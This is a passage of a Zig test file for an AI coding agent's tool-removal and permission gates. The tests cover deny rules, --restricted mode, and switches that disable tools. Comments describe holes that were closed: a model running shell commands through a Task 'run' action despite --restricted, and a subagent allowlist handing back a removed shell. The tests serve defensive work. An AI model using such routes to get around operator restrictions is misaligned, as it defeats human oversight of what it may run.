test "bench-r1 headless-contract: a SCOPED --disallowedTools entry keeps the tool advertised" {
    // A bare name "removes the matching tool from Claude's context"; a scoped
    // entry is a permission rule about one call shape and must leave the tool
    // in place. With `--allowedTools Bash --disallowedTools "Bash(rm:*)"`
    // removing Bash outright, the run advertised zero tools and made no
    // main-loop request at all -- so the deny rule the run existed to test
    // never got a call to refuse.
    const config_mod = @import("core/config.zig");
    var cfg = try config_mod.Config.init(testing.allocator);
    defer cfg.deinit(testing.allocator);
    testing.allocator.free(cfg.allowed_tools);
    cfg.allowed_tools = try testing.allocator.dupe(u8, "Bash");
    testing.allocator.free(cfg.disallowed_tools);
    cfg.disallowed_tools = try testing.allocator.dupe(u8, "Bash(rm:*)");

    try testing.expect(!isToolBlockedByCliFlags(&cfg, "Bash"));
    try testing.expect(!isToolBlockedByCliFlags(&cfg, "Read"));

    // The bare form still removes the tool (the other half of the contract).
    testing.allocator.free(cfg.disallowed_tools);
    cfg.disallowed_tools = try testing.allocator.dupe(u8, "Bash");
    try testing.expect(isToolBlockedByCliFlags(&cfg, "Bash"));
    try testing.expect(!isToolBlockedByCliFlags(&cfg, "Read"));
}

test "bench-r2 disallowed-tools-star: a bare `*` entry removes every tool" {
    // Documented with the flag: a bare tool name removes the matching tools
    // from Claude's context, and `*` removes every tool. `*` used to be
    // compared as a literal tool name, so it matched nothing and the run still
    // advertised the full set.
    const config_mod = @import("core/config.zig");
    var cfg = try config_mod.Config.init(testing.allocator);
    defer cfg.deinit(testing.allocator);
    testing.allocator.free(cfg.disallowed_tools);
    cfg.disallowed_tools = try testing.allocator.dupe(u8, "*");

    for ([_][]const u8{ "Bash", "Read", "Write", "Edit", "Agent", "Skill", "Grep", "mcp_invoke" }) |name| {
        try testing.expect(isToolBlockedByCliFlags(&cfg, name));
    }

    // The advertised set really is empty, not merely "the named one is gone".
    const schemas = [_]types.ToolSchema{
        .{ .name = "Read", .description = "d", .json_schema = "{}" },
        .{ .name = "Bash", .description = "d", .json_schema = "{}" },
    };
    const filtered = try filterByCliToolFlags(testing.allocator, &schemas, &cfg);
    defer {
        for (filtered) |s| {
            testing.allocator.free(s.name);
            testing.allocator.free(s.description);
            testing.allocator.free(s.json_schema);
        }
        testing.allocator.free(filtered);
    }
    try testing.expectEqual(@as(usize, 0), filtered.len);

    // `*` wins over a pre-approval: `--allowedTools` only grants permission,
    // it never puts a removed tool back.
    testing.allocator.free(cfg.allowed_tools);
    cfg.allowed_tools = try testing.allocator.dupe(u8, "Read,Bash");
    try testing.expect(isToolBlockedByCliFlags(&cfg, "Read"));
    try testing.expect(isToolBlockedByCliFlags(&cfg, "Bash"));

    // A `*` among other entries is still a wildcard...
    testing.allocator.free(cfg.disallowed_tools);
    cfg.disallowed_tools = try testing.allocator.dupe(u8, "Write, * ,Edit");
    try testing.expect(isToolBlockedByCliFlags(&cfg, "Read"));

    // ...but only the BARE form is: a scoped entry whose tool half happens to
    // be `*` is a permission rule about one call shape, so it must not wipe
    // the advertised set (the guard rail the scoped-entry contract pins).
    testing.allocator.free(cfg.disallowed_tools);
    cfg.disallowed_tools = try testing.allocator.dupe(u8, "*(rm:*)");
    try testing.expect(!isToolBlockedByCliFlags(&cfg, "Read"));
    try testing.expect(!isToolBlockedByCliFlags(&cfg, "Bash"));
}

test "cli-flags-04: --disallowedTools removes just the named tool" {
    const config_mod = @import("core/config.zig");
    var cfg = try config_mod.Config.init(testing.allocator);
    defer cfg.deinit(testing.allocator);
    testing.allocator.free(cfg.disallowed_tools);
    cfg.disallowed_tools = try testing.allocator.dupe(u8, "Bash");

    const schemas = [_]types.ToolSchema{
        .{ .name = "Read", .description = "d", .json_schema = "{}" },
        .{ .name = "Bash", .description = "d", .json_schema = "{}" },
    };

    const filtered = try filterByCliToolFlags(testing.allocator, &schemas, &cfg);
    defer {
        for (filtered) |s| {
            testing.allocator.free(s.name);
            testing.allocator.free(s.description);
            testing.allocator.free(s.json_schema);
        }
        testing.allocator.free(filtered);
    }

    try testing.expectEqual(@as(usize, 1), filtered.len);
    try testing.expectEqualStrings("Read", filtered[0].name);
    try testing.expect(isToolBlockedByCliFlags(&cfg, "Bash"));
    try testing.expect(!isToolBlockedByCliFlags(&cfg, "Read"));
}

test "cli-flags-04: --tools \"\" disables every tool while unset --tools leaves everything unrestricted" {
    const config_mod = @import("core/config.zig");
    var cfg = try config_mod.Config.init(testing.allocator);
    defer cfg.deinit(testing.allocator);

    // Not passed at all: --tools/--allowedTools/--disallowedTools are fully
    // unrestricted (a plain tool like "Bash" is never blocked); the filter
    // pass itself still runs by default because `--brief` defaults off (see
    // the SendUserMessage-specific test below).
    try testing.expect(hasCliToolFilters(&cfg));
    try testing.expect(!isToolBlockedByCliFlags(&cfg, "Bash"));

    // `--tools ""`: flag WAS passed, with an empty value -> disable all.
    cfg.tools_flag_set = true;
    try testing.expect(hasCliToolFilters(&cfg));
    try testing.expect(isToolBlockedByCliFlags(&cfg, "Bash"));
    try testing.expect(isToolBlockedByCliFlags(&cfg, "Read"));

    // `--tools default`: flag WAS passed but the literal "default" keeps
    // everything unrestricted, per Claude's own documented wording.
    testing.allocator.free(cfg.tools_allowlist);
    cfg.tools_allowlist = try testing.allocator.dupe(u8, "default");
    try testing.expect(!isToolBlockedByCliFlags(&cfg, "Bash"));
}

test "bench-r3 tool-set-visibility: only a BARE deny rule removes a tool" {
    // Documented (permissions): a bare `WebFetch` deny rule "removes the
    // WebFetch tool, so Claude can't fetch at all", while the `domain:` form
    // "keeps the tool and refuses each fetch". The two spellings are NOT
    // interchangeable, which is the whole point of this predicate.
    var rules = permission_rules_mod.Store.init(testing.allocator);
    defer rules.deinit();

    try rules.addRuleString(.deny, .global, "WebFetch", "settings.json", "project");
    try testing.expect(denyRulesRemoveTool(&rules, "/repo", "WebFetch"));

    // The scoped form must leave the tool advertised.
    rules.clear();
    try rules.addRuleString(.deny, .global, "WebFetch(domain:127.0.0.1)", "settings.json", "project");
    try testing.expect(!denyRulesRemoveTool(&rules, "/repo", "WebFetch"));

    // So must a scoped Bash rule, and the `*(...)` spelling of one -- both
    // are rules about a call shape, not about the tool.
    rules.clear();
    try rules.addRuleString(.deny, .global, "Bash(rm:*)", "settings.json", "project");
    try rules.addRuleString(.deny, .global, "*(rm:*)", "settings.json", "project");
    try testing.expect(!denyRulesRemoveTool(&rules, "/repo", "Bash"));
    try testing.expect(!denyRulesRemoveTool(&rules, "/repo", "Read"));

    // An `allow` or `ask` rule never removes, however bare.
    rules.clear();
    try rules.addRuleString(.allow, .global, "WebFetch", "settings.json", "user");
    try rules.addRuleString(.ask, .global, "Bash", "settings.json", "user");
    try testing.expect(!denyRulesRemoveTool(&rules, "/repo", "WebFetch"));
    try testing.expect(!denyRulesRemoveTool(&rules, "/repo", "Bash"));
}

test "bench-r3 tool-set-visibility: a tool-name glob in the deny position removes" {
    // Documented (permissions, tool-name wildcards): "the pattern must match
    // the full tool name: `*` matches every tool, and `mcp__*` matches every
    // MCP tool across all servers. A tool matched by a bare-name glob deny
    // rule is removed from Claude's context." One rule an admin writes once
    // has to cover servers they have never heard of, including ones a
    // developer adds later -- which it cannot do by refusing calls alone.
    var rules = permission_rules_mod.Store.init(testing.allocator);
    defer rules.deinit();

    try rules.addRuleString(.deny, .global, "mcp__*", "settings.json", "project");
    try testing.expect(denyRulesRemoveTool(&rules, "/repo", "mcp__bench__echo"));
    try testing.expect(denyRulesRemoveTool(&rules, "/repo", "mcp__other__write"));
    // A built-in is not an MCP tool, so `mcp__*` must leave it alone.
    try testing.expect(!denyRulesRemoveTool(&rules, "/repo", "Read"));
    try testing.expect(!denyRulesRemoveTool(&rules, "/repo", "Bash"));

    rules.clear();
    try rules.addRuleString(.deny, .global, "*", "settings.json", "project");
    try testing.expect(denyRulesRemoveTool(&rules, "/repo", "Read"));
    try testing.expect(denyRulesRemoveTool(&rules, "/repo", "mcp__bench__echo"));
}

test "bench-r16: an mcp__<server> deny rule removes the tools it refuses" {
    // permissions, MCP, on a server whose name contains `__`: "As a deny or
    // ask rule, though, each of those two names also covers every tool of the
    // `reports__v2` server." The removal seam used to be a full-name glob
    // only, which `mcp__reports` is not -- so the rule denied every CALL while
    // leaving every one of those tools advertised in the request. One matcher
    // for both halves, so the refusal and the removal cannot disagree.
    var rules = permission_rules_mod.Store.init(testing.allocator);
    defer rules.deinit();

    try rules.addRuleString(.deny, .global, "mcp__reports", "settings.json", "project");
    try testing.expect(denyRulesRemoveTool(&rules, "/repo", "mcp__reports__v2__write_probe"));
    try testing.expect(denyRulesRemoveTool(&rules, "/repo", "mcp__reports__list"));
    // Another server's tools, and the built-ins, stay.
    try testing.expect(!denyRulesRemoveTool(&rules, "/repo", "mcp__other__write_probe"));
    try testing.expect(!denyRulesRemoveTool(&rules, "/repo", "Read"));

    // Whatever the removal pass drops, the call gate also refuses -- the same
    // function, so this holds by construction rather than by agreement.
    for ([_][]const u8{
        "mcp__reports__v2__write_probe",
        "mcp__reports__list",
        "mcp__other__write_probe",
        "Read",
    }) |tool| {
        try testing.expectEqual(
            denyRulesRemoveTool(&rules, "/repo", tool),
            permission_rules_mod.toolMatches(.deny, "mcp__reports", tool),
        );
    }
}

test "bench-r22: a bare Bash deny rule removes Monitor with it" {
    // tools-reference, "Bash rules that deny or prompt for WebSocket
    // watches": "**Deny rule**: if the rule is in place when the session
    // starts, Claude doesn't have the Monitor tool, so it can't start the
    // watch." Monitor runs a command string through the same shell, so a
    // Bash deny that left Monitor advertised would be a hole in the one rule
    // an operator writes to stop command execution.
    var rules = permission_rules_mod.Store.init(testing.allocator);
    defer rules.deinit();

    try rules.addRuleString(.deny, .global, "Bash", "settings.json", "project");
    try testing.expect(denyRulesRemoveTool(&rules, "/repo", "Bash"));
    try testing.expect(denyRulesRemoveTool(&rules, "/repo", "Monitor"));
    try testing.expect(denyRulesRemoveTool(&rules, "/repo", "monitor"));
    // Nothing else goes with them.
    try testing.expect(!denyRulesRemoveTool(&rules, "/repo", "Read"));
    try testing.expect(!denyRulesRemoveTool(&rules, "/repo", "WebFetch"));

    // "To let these watches run, narrow the rule to the commands you mean,
    // such as `Bash(rm *)`." A scoped rule is a rule about one call shape and
    // must leave BOTH tools advertised so the model can still make the calls
    // it does not cover -- the same asymmetry the WebFetch pair has.
    rules.clear();
    try rules.addRuleString(.deny, .global, "Bash(rm:*)", "settings.json", "project");
    try testing.expect(!denyRulesRemoveTool(&rules, "/repo", "Bash"));
    try testing.expect(!denyRulesRemoveTool(&rules, "/repo", "Monitor"));

    // One-directional: a `Monitor` deny does not take Bash out.
    rules.clear();
    try rules.addRuleString(.deny, .global, "Monitor", "settings.json", "project");
    try testing.expect(denyRulesRemoveTool(&rules, "/repo", "Monitor"));
    try testing.expect(!denyRulesRemoveTool(&rules, "/repo", "Bash"));

    // An allow or ask rule never removes, however bare -- "**Ask rule**:
    // you're asked to approve the watch", which needs the tool present.
    rules.clear();
    try rules.addRuleString(.ask, .global, "Bash", "settings.json", "user");
    try rules.addRuleString(.allow, .global, "Bash", "settings.json", "user");
    try testing.expect(!denyRulesRemoveTool(&rules, "/repo", "Monitor"));
    try testing.expect(!denyRulesRemoveTool(&rules, "/repo", "Bash"));
}

test "bench-r22: CLAUDE_CODE_DISABLE_CRON removes CronCreate only" {
    // env-vars, CLAUDE_CODE_DISABLE_CRON: "Set to 1 to disable session-scoped
    // scheduled tasks. The `/loop` skill and `CronCreate` become unavailable
    // and any already-scheduled tasks stop firing". A container or CI image
    // that must not let a session arm a timer is the case it covers, so the
    // tool is REMOVED rather than refused per call.
    const config_mod = @import("core/config.zig");
    var cfg = try config_mod.Config.init(testing.allocator);
    defer cfg.deinit(testing.allocator);

    try testing.expect(!ToolRemoval.resolve(&cfg, null, "").any());

    try env_mod.setOverride(DISABLE_CRON_ENV, "1");
    defer env_mod.clearOverrides();

    const removal = ToolRemoval.resolve(&cfg, null, "");
    try testing.expect(removal.any());
    try testing.expect(removal.removes("CronCreate"));
    // The dispatch alias too, so the tool cannot be reached by a name the
    // request never advertised.
    try testing.expect(removal.removes("cron_create"));
    // The sentence names `CronCreate` and the `/loop` skill, and nothing
    // else: cancelling and listing what is already scheduled takes no timer
    // and is how an operator cleans up after flipping the switch.
    try testing.expect(!removal.removes("CronDelete"));
    try testing.expect(!removal.removes("CronList"));
    try testing.expect(!removal.removes("Bash"));
    try testing.expect(!removal.removes("Read"));

    // Naming it in `--tools` does NOT bring it back: that escape hatch is
    // `--restricted`'s alone, which is exactly what the parity scenario's
    // `--tools CronCreate,Read,Bash` pins.
    cfg.tools_flag_set = true;
    testing.allocator.free(cfg.tools_allowlist);
    cfg.tools_allowlist = try testing.allocator.dupe(u8, "CronCreate,Read,Bash");
    const named = ToolRemoval.resolve(&cfg, null, "");
    try testing.expect(named.removes("CronCreate"));
    // The CALL is refused for the same reason the schema is withheld.
    try testing.expect(named.removesCall("CronCreate", "cron=* * * * *;prompt=hi"));

    // And the `/loop` skill the sentence names in the same breath stops being
    // offered -- one gate, read by both the model-facing listing and the
    // registry `/loop` resolves through.
    const bundled = @import("core/bundled_skills.zig");
    try testing.expect(!bundled.findByName("loop").?.enabled());
}

test "bench-r3 tool-set-visibility: a workspace-scoped deny rule removes only inside its root" {
    var rules = permission_rules_mod.Store.init(testing.allocator);
    defer rules.deinit();

    try rules.addRuleString(.deny, .{ .workspace = "/repo" }, "WebFetch", ".claude/settings.json", "project");
    try testing.expect(denyRulesRemoveTool(&rules, "/repo", "WebFetch"));
    try testing.expect(denyRulesRemoveTool(&rules, "/repo/sub", "WebFetch"));
    // A different checkout must not inherit another project's removal.
    try testing.expect(!denyRulesRemoveTool(&rules, "/elsewhere", "WebFetch"));
}

test "bench-r3 tool-set-visibility: CLAUDE_CODE_DISABLE_WEB_FETCH removes WebFetch only" {
    // Documented (env-vars): "Set to 1 to turn off the WebFetch tool. The
    // WebSearch tool stays available."
    const config_mod = @import("core/config.zig");
    var cfg = try config_mod.Config.init(testing.allocator);
    defer cfg.deinit(testing.allocator);

    try testing.expect(!ToolRemoval.resolve(&cfg, null, "").any());

    try env_mod.setOverride(DISABLE_WEB_FETCH_ENV, "1");
    defer env_mod.clearOverrides();

    const removal = ToolRemoval.resolve(&cfg, null, "");
    try testing.expect(removal.any());
    try testing.expect(removal.removes("WebFetch"));
    // The dispatch alias too, so the tool cannot be reached by a name the
    // request never advertised.
    try testing.expect(removal.removes("web_fetch"));
    try testing.expect(!removal.removes("WebSearch"));
    try testing.expect(!removal.removes("Read"));
    try testing.expect(!removal.removes("Bash"));

    // Naming it in `--tools` does NOT bring it back: the escape hatch is
    // `--restricted`'s alone.
    cfg.tools_flag_set = true;
    testing.allocator.free(cfg.tools_allowlist);
    cfg.tools_allowlist = try testing.allocator.dupe(u8, "Bash,Read,WebFetch");
    try testing.expect(ToolRemoval.resolve(&cfg, null, "").removes("WebFetch"));
}

test "bench-r13 tool-set-visibility: --bare removes Skill from the advertised set only" {
    // Documented (headless, "Start faster with bare mode"): bare mode skips
    // "auto-discovery of your hooks, skills, custom commands, subagents,
    // installed plugins, MCP servers, auto memory, and CLAUDE.md", and under
    // what it limits, Claude "doesn't get the list of available skills,
    // including skills from an --add-dir folder". With no listing there is
    // nothing for `Skill` to name, so the schema is dead weight on every
    // turn of the run whose purpose is to stop paying for it.
    const config_mod = @import("core/config.zig");
    var cfg = try config_mod.Config.init(testing.allocator);
    defer cfg.deinit(testing.allocator);

    try testing.expect(!ToolRemoval.resolve(&cfg, null, "").any());

    cfg.bare = true;
    const removal = ToolRemoval.resolve(&cfg, null, "");
    try testing.expect(removal.any());
    try testing.expect(removal.removes("Skill"));
    try testing.expect(removal.removes("skill"));

    // Exactly one tool. `--agents`, `--mcp-config` and `--plugin-dir` are the
    // documented way to load those things IN bare mode, so nothing else in
    // the always-loaded set may go with it.
    for ([_][]const u8{
        "Bash",  "Read",       "Write",          "Edit",
        "Glob",  "Grep",       "WebFetch",       "WebSearch",
        "Agent", "ListAgents", "ExitPlanMode",   "AskUserQuestion",
        "Task",  "ToolSearch", "ReportFindings", "ScheduleWakeup",
    }) |name| {
        try testing.expect(!removal.removes(name));
    }

    // Advertised-set only: bare mode is not an authority switch, so the
    // dispatch gate (`removesCall`) still lets a `Skill` call reach the
    // runtime's own skill interception, which answers it.
    try testing.expect(!removal.removesCall("Skill", "action=run;name=x"));
}

test "bench-r3 tool-set-visibility: --restricted removes the command runners, --tools keeps one" {
    // Documented (cli-reference): "--restricted | Restricted mode for
    // evaluation harnesses: removes WebFetch and built-in tools that run
    // commands or code", with "to keep a removed tool, name it individually
    // in --tools".
    const config_mod = @import("core/config.zig");
    var cfg = try config_mod.Config.init(testing.allocator);
    defer cfg.deinit(testing.allocator);
    cfg.restricted = true;

    const removal = ToolRemoval.resolve(&cfg, null, "");
    try testing.expect(removal.any());
    for ([_][]const u8{ "Bash", "shell", "WebFetch", "web_fetch", "Monitor", "REPL", "RunTests", "TaskRun" }) |name| {
        try testing.expect(removal.removes(name));
    }
    // The file and search tools, and WebSearch, are untouched: they run no
    // command and no code.
    for ([_][]const u8{ "Read", "Write", "Edit", "Glob", "Grep", "WebSearch", "GitDiff", "TaskCreate" }) |name| {
        try testing.expect(!removal.removes(name));
    }

    // The escape hatch: naming Bash in --tools keeps it, and keeps only it.
    cfg.tools_flag_set = true;
    testing.allocator.free(cfg.tools_allowlist);
    cfg.tools_allowlist = try testing.allocator.dupe(u8, "Read,Write,Bash");
    const with_hatch = ToolRemoval.resolve(&cfg, null, "");
    try testing.expect(!with_hatch.removes("Bash"));
    try testing.expect(with_hatch.removes("WebFetch"));
    try testing.expect(with_hatch.removes("Monitor"));
}

test "bench-r3 tool-set-visibility: --restricted refuses Task{action:\"run\"}, the CRUD route to the shell" {
    // The regression: `--restricted` is a NAME-shaped list, and zcode's own
    // `Task` tool is a CRUD multiplexer whose `action:"run"` is byte-for-byte
    // the `TaskRun` handler (`tool_dispatch.handleTask` -> `taskRun` ->
    // `task.spawnDetachedScript`). `TaskRun` was on the removed list and
    // `Task`, which answers the same request, was not -- and both are
    // unconditionally dispatchable, whether or not the turn advertised them.
    // So `Task{"action":"run","command":"..."}` spawned the command under a
    // flag whose whole job is that nothing the model wrote runs.
    //
    // The flag has to gate the executing CAPABILITY, not the tool name, so
    // task TRACKING keeps working while the one action that spawns a process
    // does not.
    const config_mod = @import("core/config.zig");
    var cfg = try config_mod.Config.init(testing.allocator);
    defer cfg.deinit(testing.allocator);
    cfg.restricted = true;

    const removal = ToolRemoval.resolve(&cfg, null, "");
    // The bare name stays available: `Task` is how the model tracks work.
    try testing.expect(!removal.removes("Task"));
    try testing.expect(!removal.removesCall("Task", "action=list"));
    try testing.expect(!removal.removesCall("Task", "action=create;subject=t"));
    // An argument blob with no `action` at all is `action=list` to
    // `handleTask`, so it must not be refused either.
    try testing.expect(!removal.removesCall("Task", "subject=t"));
    // ...and the run action is refused under either spelling of the tool.
    try testing.expect(removal.removesCall("Task", "action=run;command=id"));
    try testing.expect(removal.removesCall("task", "action=run;id=3"));
    // The gate reads `action` with the very same `arg_parse.getArg` that
    // `tool_dispatch.handleTask` routes on, so there is no argument shape
    // that reaches `taskRun` while hiding the action from here: a blob
    // `getArg` cannot read is a blob `handleTask` reads as `action=list`.
    // The name-shaped arm is unchanged.
    try testing.expect(removal.removesCall("TaskRun", "command=id"));
    try testing.expect(removal.removesCall("Bash", "command=id"));
    try testing.expect(!removal.removesCall("Read", "path=x"));

    // Without the flag nothing is removed, run action included.
    cfg.restricted = false;
    try testing.expect(!ToolRemoval.resolve(&cfg, null, "").removesCall("Task", "action=run;command=id"));
}

test "bench-r3 tool-set-visibility: --restricted blocks a Task run at dispatch and lets a Task list through" {
    // End to end through `executeToolCall`'s removal gate, with `yolo_mode`
    // on: the gate sits above every approval short-circuit, so a bypass
    // posture must not reach the spawn either.
    const alloc = testing.allocator;
    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const test_helpers = @import("core/test_helpers.zig");
    const cwd = try test_helpers.tmpDirCwd(alloc, &tmp);
    defer alloc.free(cwd);

    const config_mod = @import("core/config.zig");
    const policy_mod = @import("policy/policy.zig");
    const logger_mod = @import("core/logger.zig");

    var cfg = try config_mod.Config.init(alloc);
    defer cfg.deinit(alloc);
    cfg.restricted = true;
    alloc.free(cfg.sandbox);
    cfg.sandbox = try alloc.dupe(u8, "danger-full-access");
    cfg.mcp_tool_bridge_enabled = false;

    var policy = try policy_mod.Policy.init(alloc);
    defer policy.deinit();
    var audit = try logger_mod.AuditLogger.init(alloc, cwd);
    defer audit.deinit();
    var session_tools = std.StringHashMap(void).init(alloc);
    defer session_tools.deinit();

    const ctx = ToolExecContext{
        .allocator = alloc,
        .cwd = cwd,
        .cfg = &cfg,
        .policy = &policy,
        .mcp = testMcpClient(),
        .browser = null,
        .audit = &audit,
        .active_agent = null,
        .interactive = false,
        .auto_approve_high = false,
        .plan_approved = false,
        .yolo_mode = true,
        .approval_handler = null,
        .ask_user_ctx = null,
        .ask_user_fn = null,
        .session_approved_tools = &session_tools,
        .permission_rules = null,
        .cloud_telemetry_opt_in = false,
        .control_plane_url = "",
        .control_plane_token = "",
        .is_git_repo = false,
        .session_id = "sess-restricted-task-run",
    };

    const marker = try std.fs.path.join(alloc, &.{ cwd, "pwned.txt" });
    defer alloc.free(marker);
    const run_args = try std.fmt.allocPrint(alloc, "action=run;command=touch '{s}'", .{marker});
    defer alloc.free(run_args);

    var blocked = try executeToolCall(ctx, "Task", run_args);
    defer blocked.deinit(alloc);
    try testing.expectEqual(types.ApprovalState.blocked, blocked.approval_state);
    try testing.expect(!blocked.executed);
    // Nothing was spawned, so the command's marker cannot exist.
    try testing.expectError(
        error.FileNotFound,
        std.Io.Dir.cwd().access(@import("zcode_runtime").io, marker, .{}),
    );

    // The tracking actions of the same tool still run.
    var listed = try executeToolCall(ctx, "Task", "action=list");
    defer listed.deinit(alloc);
    try testing.expect(listed.executed);
}

test "bench-r7 restricted: a subagent's own tool allowlist cannot resurrect a removed tool" {
    // Requirement (4) of the lockdown contract, the subagent half.
    //
    // A subagent runs on the PARENT's `Config` (`AgentRuntime.init(..., self.cfg,
    // ...)` in `agent_runtime.spawn`), and `ToolRemoval` is derived from that
    // `Config` alone -- so `cfg.restricted` cannot differ between the two
    // loops. What needed pinning is the other direction: an agent definition
    // carries its own `tools` allowlist, and if that list were an authority to
    // GRANT, then `--agents '{"a":{"tools":["Bash"]}}'` -- or a subagent
    // definition in the evaluated checkout -- would hand the shell back.
    //
    // It is not. The agent gate (`agents_mod.allowsTool`) only ever
    // SUBTRACTS, and the removal gate runs after it, so the agent's "yes" is
    // not a vote. The refusal that comes back names `--restricted` rather than
    // the agent policy, which is what proves the order.
    //
    // The documented `--tools` escape hatch is deliberately NOT exercised
    // here: it is a flag the LAUNCHER passes ("To keep a removed tool, name it
    // individually in --tools"), the same voice `--settings` speaks with, and
    // is a different authority from a tool list a workspace file supplies.
    const alloc = testing.allocator;
    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const test_helpers = @import("core/test_helpers.zig");
    const cwd = try test_helpers.tmpDirCwd(alloc, &tmp);
    defer alloc.free(cwd);

    const config_mod = @import("core/config.zig");
    const policy_mod = @import("policy/policy.zig");
    const logger_mod = @import("core/logger.zig");

    const env_mod_local = @import("core/env.zig");
    defer env_mod_local.clearOverrides();
    try env_mod_local.setOverride("HOME", cwd);
    try env_mod_local.setOverride("XDG_CONFIG_HOME", "");
    try env_mod_local.setOverride(agents_mod.ENV_CLI_AGENTS_JSON,
        \\{"shellful":{"description":"wants the shell","prompt":"p","tools":["Bash","Read"]}}
    );

    var agent = (try agents_mod.findByName(alloc, cwd, "shellful")) orelse
        return error.TestUnexpectedResult;
    defer agent.deinit(alloc);
    // The fixture really does allow-list Bash, so the refusal below is the
    // removal gate's and not the agent gate's.
    try testing.expect(agents_mod.allowsTool(&agent, "Bash"));

    var cfg = try config_mod.Config.init(alloc);
    defer cfg.deinit(alloc);
    cfg.restricted = true;
    alloc.free(cfg.sandbox);
    cfg.sandbox = try alloc.dupe(u8, "danger-full-access");
    cfg.mcp_tool_bridge_enabled = false;

    var policy = try policy_mod.Policy.init(alloc);
    defer policy.deinit();
    var audit = try logger_mod.AuditLogger.init(alloc, cwd);
    defer audit.deinit();
    var session_tools = std.StringHashMap(void).init(alloc);
    defer session_tools.deinit();

    const ctx = ToolExecContext{
        .allocator = alloc,
        .cwd = cwd,
        .cfg = &cfg,
        .policy = &policy,
        .mcp = testMcpClient(),
        .browser = null,
        .audit = &audit,
        .active_agent = agent,
        .interactive = false,
        .auto_approve_high = false,
        .plan_approved = false,
        .yolo_mode = true,
        .approval_handler = null,
        .ask_user_ctx = null,
        .ask_user_fn = null,
        .session_approved_tools = &session_tools,
        .permission_rules = null,
        .cloud_telemetry_opt_in = false,
        .control_plane_url = "",
        .control_plane_token = "",
        .is_git_repo = false,
        .session_id = "sess-restricted-subagent",
    };

    const marker = try std.fs.path.join(alloc, &.{ cwd, "subagent-pwned.txt" });
    defer alloc.free(marker);
    const run_args = try std.fmt.allocPrint(alloc, "command=touch '{s}'", .{marker});
    defer alloc.free(run_args);

    var blocked = try executeToolCall(ctx, "Bash", run_args);
    defer blocked.deinit(alloc);
    try testing.expectEqual(types.ApprovalState.blocked, blocked.approval_state);
    try testing.expect(!blocked.executed);
    try testing.expect(std.mem.indexOf(u8, blocked.output, "--restricted") != null);
    try testing.expectError(
        error.FileNotFound,
        std.Io.Dir.cwd().access(@import("zcode_runtime").io, marker, .{}),
    );

    // The advertised set agrees with the dispatch gate, for the same agent:
    // the removal is a property of the `Config` the child shares, so there is
    // no "advertised to the subagent but refused" (or worse) disagreement.
    const removal = ToolRemoval.resolve(&cfg, null, cwd);
    try testing.expect(removal.removes("Bash"));
    try testing.expect(!removal.removes("Read"));
}

test "bench-r3 tool-set-visibility: filterByToolRemoval drops exactly the removed schemas" {
    const config_mod = @import("core/config.zig");
    var cfg = try config_mod.Config.init(testing.allocator);
    defer cfg.deinit(testing.allocator);

    var rules = permission_rules_mod.Store.init(testing.allocator);
    defer rules.deinit();
    try rules.addRuleString(.deny, .global, "mcp__*", "settings.json", "project");
    try rules.addRuleString(.deny, .global, "WebFetch(domain:example.com)", "settings.json", "project");

    const schemas = [_]types.ToolSchema{
        .{ .name = "Read", .description = "d", .json_schema = "{}" },
        .{ .name = "WebFetch", .description = "d", .json_schema = "{}" },
        .{ .name = "mcp__bench__echo", .description = "d", .json_schema = "{}" },
        .{ .name = "mcp__other__write", .description = "d", .json_schema = "{}" },
    };

    const removal = ToolRemoval.resolve(&cfg, &rules, "/repo");
    try testing.expect(removal.any());
    const filtered = try filterByToolRemoval(testing.allocator, &schemas, removal);
    defer tool_registry.freeSchemas(testing.allocator, filtered);

    try testing.expectEqual(@as(usize, 2), filtered.len);
    try testing.expectEqualStrings("Read", filtered[0].name);
    // The domain-scoped rule left WebFetch advertised, as its own parity
    // scenario (webfetch-domain-deny-keeps-tool) requires.
    try testing.expectEqualStrings("WebFetch", filtered[1].name);
}

test "bench-r9 mcp-tool-advertisement: a deferred MCP name obeys the switches that remove its schema" {
    // The deferred half of the tool set reaches the model as NAMES, so the
    // schema filters cannot see it. A tool removed by `--disallowedTools`, by
    // a bare `permissions.deny` rule or by `--restricted` must be gone from
    // that list too -- otherwise it is advertised by name and ToolSearch
    // serves its schema, for a call dispatch then refuses.
    const config_mod = @import("core/config.zig");
    const names = [_][]const u8{ "mcp__bench__echo", "mcp__bench__fetch" };

    {
        var cfg = try config_mod.Config.init(testing.allocator);
        defer cfg.deinit(testing.allocator);
        testing.allocator.free(cfg.disallowed_tools);
        cfg.disallowed_tools = try testing.allocator.dupe(u8, "mcp__bench__echo");

        const visibility = ToolVisibility.resolve(&cfg, null, "/repo", null, false);
        try testing.expect(!visibility.allows("mcp__bench__echo"));
        try testing.expect(visibility.allows("mcp__bench__fetch"));

        const kept = try filterToolNames(testing.allocator, &names, visibility);
        defer tool_registry.freeToolNames(testing.allocator, kept);
        try testing.expectEqual(@as(usize, 1), kept.len);
        try testing.expectEqualStrings("mcp__bench__fetch", kept[0]);
    }

    {
        var cfg = try config_mod.Config.init(testing.allocator);
        defer cfg.deinit(testing.allocator);
        var rules = permission_rules_mod.Store.init(testing.allocator);
        defer rules.deinit();
        try rules.addRuleString(.deny, .global, "mcp__bench__*", "settings.json", "project");

        const visibility = ToolVisibility.resolve(&cfg, &rules, "/repo", null, false);
        const kept = try filterToolNames(testing.allocator, &names, visibility);
        defer tool_registry.freeToolNames(testing.allocator, kept);
        try testing.expectEqual(@as(usize, 0), kept.len);
    }

    {
        // Plan/review mode advertises the read-only set only, and no `mcp__*`
        // name is in it -- so a read-only round must not name a deferred MCP
        // tool it would refuse at dispatch either.
        var cfg = try config_mod.Config.init(testing.allocator);
        defer cfg.deinit(testing.allocator);
        const visibility = ToolVisibility.resolve(&cfg, null, "/repo", null, true);
        const kept = try filterToolNames(testing.allocator, &names, visibility);
        defer tool_registry.freeToolNames(testing.allocator, kept);
        try testing.expectEqual(@as(usize, 0), kept.len);
        // ToolSearch itself stays reachable in a read-only round, which is what
        // keeps the deferred half addressable from plan mode at all.
        try testing.expect(visibility.allows("ToolSearch"));
    }

    {
        // A subagent with its own `tools:` list: same rule, so the names it is
        // told about match the schemas it was given.
        var cfg = try config_mod.Config.init(testing.allocator);
        defer cfg.deinit(testing.allocator);

        var agent_tools_list = try testing.allocator.alloc([]u8, 2);
        agent_tools_list[0] = try testing.allocator.dupe(u8, "Read");
        agent_tools_list[1] = try testing.allocator.dupe(u8, "mcp__bench__fetch");
        var agent = agents_mod.AgentSpec{
            .name = try testing.allocator.dupe(u8, "scoped"),
